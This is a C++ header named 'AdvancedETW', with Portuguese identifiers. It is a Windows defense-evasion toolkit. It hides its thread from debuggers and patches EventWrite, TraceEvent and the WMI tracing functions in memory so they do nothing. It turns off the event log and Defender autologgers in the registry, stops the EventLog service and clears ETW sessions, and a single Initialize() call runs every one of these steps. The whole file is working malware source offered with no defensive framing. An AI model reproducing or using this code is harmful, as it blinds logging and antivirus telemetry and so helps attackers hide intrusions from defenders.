#pragma once
#include <windows.h>
#include <winternl.h>
#include <evntprov.h>
#include <tlhelp32.h>
#include <vector>
#include <cstdio>
#include <wevtapi.h>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "wevtapi.lib")

namespace AdvancedETW {

    typedef NTSTATUS(NTAPI* pNtTraceControl)(ULONG, PVOID, ULONG, PVOID, ULONG, PULONG);
    typedef NTSTATUS(NTAPI* pNtSetInformationThread)(HANDLE, THREADINFOCLASS, PVOID, ULONG);
    typedef NTSTATUS(NTAPI* pNtSetInformationProcess)(HANDLE, PROCESSINFOCLASS, PVOID, ULONG);

    inline bool HideThreadFromDebugger() {
        HMODULE ntdll = GetModuleHandleA("ntdll.dll");
        if (!ntdll) return false;

        auto NtSetInfoThread = (pNtSetInformationThread)GetProcAddress(ntdll, "NtSetInformationThread");
        if (!NtSetInfoThread) return false;

        ULONG esconder = 1;
        NTSTATUS status = NtSetInfoThread(GetCurrentThread(), (THREADINFOCLASS)0x11, &esconder, sizeof(esconder));
        return status >= 0;
    }

    inline bool PatchKernel32EventWrite() {
        HMODULE kernel32 = GetModuleHandleA("kernel32.dll");
        if (!kernel32) return false;

        const char* funcoes[] = {"EventWrite", "EventWriteTransfer", "EventWriteString"};
        BYTE patch[] = {0x33, 0xC0, 0xC3};
        bool patcheou = false;

        for (const char* nome : funcoes) {
            void* func = GetProcAddress(kernel32, nome);
            if (func) {
                DWORD old;
                if (VirtualProtect(func, sizeof(patch), PAGE_EXECUTE_READWRITE, &old)) {
                    memcpy(func, patch, sizeof(patch));
                    VirtualProtect(func, sizeof(patch), old, &old);
                    patcheou = true;
                }
            }
        }
        return patcheou;
    }

    inline bool DisableViaRegistry() {
        const wchar_t* chaves[] = {
            L"SYSTEM\\CurrentControlSet\\Control\\WMI\\Autologger\\EventLog-Application",
            L"SYSTEM\\CurrentControlSet\\Control\\WMI\\Autologger\\EventLog-System",
            L"SYSTEM\\CurrentControlSet\\Control\\WMI\\Autologger\\DefenderApiLogger",
            L"SYSTEM\\CurrentControlSet\\Control\\WMI\\Autologger\\DefenderAuditLogger",
            L"SYSTEM\\CurrentControlSet\\Services\\EventLog",
            L"SYSTEM\\CurrentControlSet\\Services\\WdiServiceHost",
        };

        bool desabilitou = false;
        for (const wchar_t* chave : chaves) {
            HKEY hKey = nullptr;
            if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, chave, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
                DWORD zero = 0;
                RegSetValueExW(hKey, L"Start", 0, REG_DWORD, (BYTE*)&zero, sizeof(zero));
                RegSetValueExW(hKey, L"Enabled", 0, REG_DWORD, (BYTE*)&zero, sizeof(zero));
                RegCloseKey(hKey);
                desabilitou = true;
            }
        }
        return desabilitou;
    }

    inline bool NeutralizeTLSCallbacks() {
        HMODULE base = GetModuleHandleA(nullptr);
        PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)base;
        PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)base + dosHeader->e_lfanew);

        IMAGE_DATA_DIRECTORY* tlsDir = &ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
        if (tlsDir->VirtualAddress == 0) return false;

        PIMAGE_TLS_DIRECTORY tlsData = (PIMAGE_TLS_DIRECTORY)((BYTE*)base + tlsDir->VirtualAddress);

        if (tlsData->AddressOfCallBacks) {
            DWORD old;
            if (VirtualProtect((void*)tlsData->AddressOfCallBacks, sizeof(PVOID), PAGE_EXECUTE_READWRITE, &old)) {
                *(PVOID*)tlsData->AddressOfCallBacks = nullptr;
                VirtualProtect((void*)tlsData->AddressOfCallBacks, sizeof(PVOID), old, &old);
                return true;
            }
        }
        return false;
    }

    inline bool PatchAdvapi32() {
        HMODULE advapi32 = LoadLibraryA("advapi32.dll");
        if (!advapi32) return false;

        const char* funcoes[] = {"RegisterTraceGuidsW", "RegisterTraceGuidsA", "TraceEvent", "TraceMessage"};
        BYTE patch[] = {0xB8, 0x00, 0x00, 0x00, 0x00, 0xC3};
        bool patcheou = false;

        for (const char* nome : funcoes) {
            void* func = GetProcAddress(advapi32, nome);
            if (func) {
                DWORD old;
                if (VirtualProtect(func, sizeof(patch), PAGE_EXECUTE_READWRITE, &old)) {
                    memcpy(func, patch, sizeof(patch));
                    VirtualProtect(func, sizeof(patch), old, &old);
                    patcheou = true;
                }
            }
        }
        return patcheou;
    }

    inline bool DisableEventLogService() {
        SC_HANDLE hSCM = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
        if (!hSCM) return false;

        SC_HANDLE hService = OpenServiceW(hSCM, L"EventLog", SERVICE_CHANGE_CONFIG | SERVICE_STOP);
        if (hService) {
            SERVICE_STATUS status;
            ControlService(hService, SERVICE_CONTROL_STOP, &status);
            CloseServiceHandle(hService);
        }

        CloseServiceHandle(hSCM);
        return true;
    }

    inline bool PatchWMI() {
        HMODULE wmiDll = LoadLibraryA("wmiclnt.dll");
        if (!wmiDll) return false;

        const char* funcoes[] = {"WmiOpenTraceW", "WmiTraceMessage", "WmiQueryTraceInformation"};
        BYTE patch[] = {0xC3};
        bool patcheou = false;

        for (const char* nome : funcoes) {
            void* func = GetProcAddress(wmiDll, nome);
            if (func) {
                DWORD old;
                if (VirtualProtect(func, sizeof(patch), PAGE_EXECUTE_READWRITE, &old)) {
                    memcpy(func, patch, sizeof(patch));
                    VirtualProtect(func, sizeof(patch), old, &old);
                    patcheou = true;
                }
            }
        }

        FreeLibrary(wmiDll);
        return patcheou;
    }

    inline bool ClearETWSessions() {
        auto NtTraceCtrl = (pNtTraceControl)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtTraceControl");
        if (!NtTraceCtrl) return false;

        ULONG bufferSize = 4096;
        std::vector<BYTE> buffer(bufferSize);
        ULONG returnLength = 0;

        if (NtTraceCtrl(7, buffer.data(), bufferSize, buffer.data(), bufferSize, &returnLength) >= 0) {
            return true;
        }

        return false;
    }

    inline bool DisableProcessTracing() {
        HMODULE ntdll = GetModuleHandleA("ntdll.dll");
        auto NtSetInfoProcess = (pNtSetInformationProcess)GetProcAddress(ntdll, "NtSetInformationProcess");
        if (!NtSetInfoProcess) return false;

        ULONG callbackFilter = 1;
        NTSTATUS status = NtSetInfoProcess(GetCurrentProcess(), (PROCESSINFOCLASS)0x28, &callbackFilter, sizeof(callbackFilter));
        return status >= 0;
    }

    inline bool ClearKnownLoggers() {
        const wchar_t* loggers[] = {
            L"Microsoft-Windows-Kernel-Processor-Power",
            L"Microsoft-Windows-Kernel-Boot",
            L"Microsoft-Windows-Kernel-General",
            L"DxCpl",
            L"Microsoft-Windows-Diagnosis-Scripted"
        };

        bool limpou = false;
        for (const wchar_t* logger : loggers) {
            HKEY hKey = nullptr;
            wchar_t chave[256];
            swprintf_s(chave, 256, L"SYSTEM\\CurrentControlSet\\Control\\WMI\\Autologger\\%s", logger);

            if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, chave, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
                DWORD zero = 0;
                RegSetValueExW(hKey, L"Start", 0, REG_DWORD, (BYTE*)&zero, sizeof(zero));
                RegCloseKey(hKey);
                limpou = true;
            }
        }
        return limpou;
    }

    inline bool ObfuscateEventWrite() {
        HMODULE kernel32 = GetModuleHandleA("kernel32.dll");
        void* eventWrite = GetProcAddress(kernel32, "EventWrite");
        if (!eventWrite) return false;

        DWORD old;
        if (VirtualProtect(eventWrite, 16, PAGE_EXECUTE_READWRITE, &old)) {
            BYTE nops[16] = {0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
                            0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0xC3};
            memcpy(eventWrite, nops, 16);
            VirtualProtect(eventWrite, 16, old, &old);
            return true;
        }
        return false;
    }

    inline bool PatchWMIQuery() {
        HMODULE fastprox = LoadLibraryA("fastprox.dll");
        if (!fastprox) return false;

        BYTE patch[] = {0x33, 0xC0, 0xC3};

        void* func = GetProcAddress(fastprox, "?QueryAllData@CWmiProviderConfiguration@@");
        if (func) {
            DWORD old;
            if (VirtualProtect(func, sizeof(patch), PAGE_EXECUTE_READWRITE, &old)) {
                memcpy(func, patch, sizeof(patch));
                VirtualProtect(func, sizeof(patch), old, &old);
            }
        }

        FreeLibrary(fastprox);
        return true;
    }

    inline bool Initialize() {
        bool success = false;
        success |= HideThreadFromDebugger();
        success |= PatchKernel32EventWrite();
        success |= DisableViaRegistry();
        success |= NeutralizeTLSCallbacks();
        success |= PatchAdvapi32();
        success |= DisableEventLogService();
        success |= PatchWMI();
        success |= ClearETWSessions();
        success |= DisableProcessTracing();
        success |= ClearKnownLoggers();
        success |= ObfuscateEventWrite();
        success |= PatchWMIQuery();
        return true;
    }
}
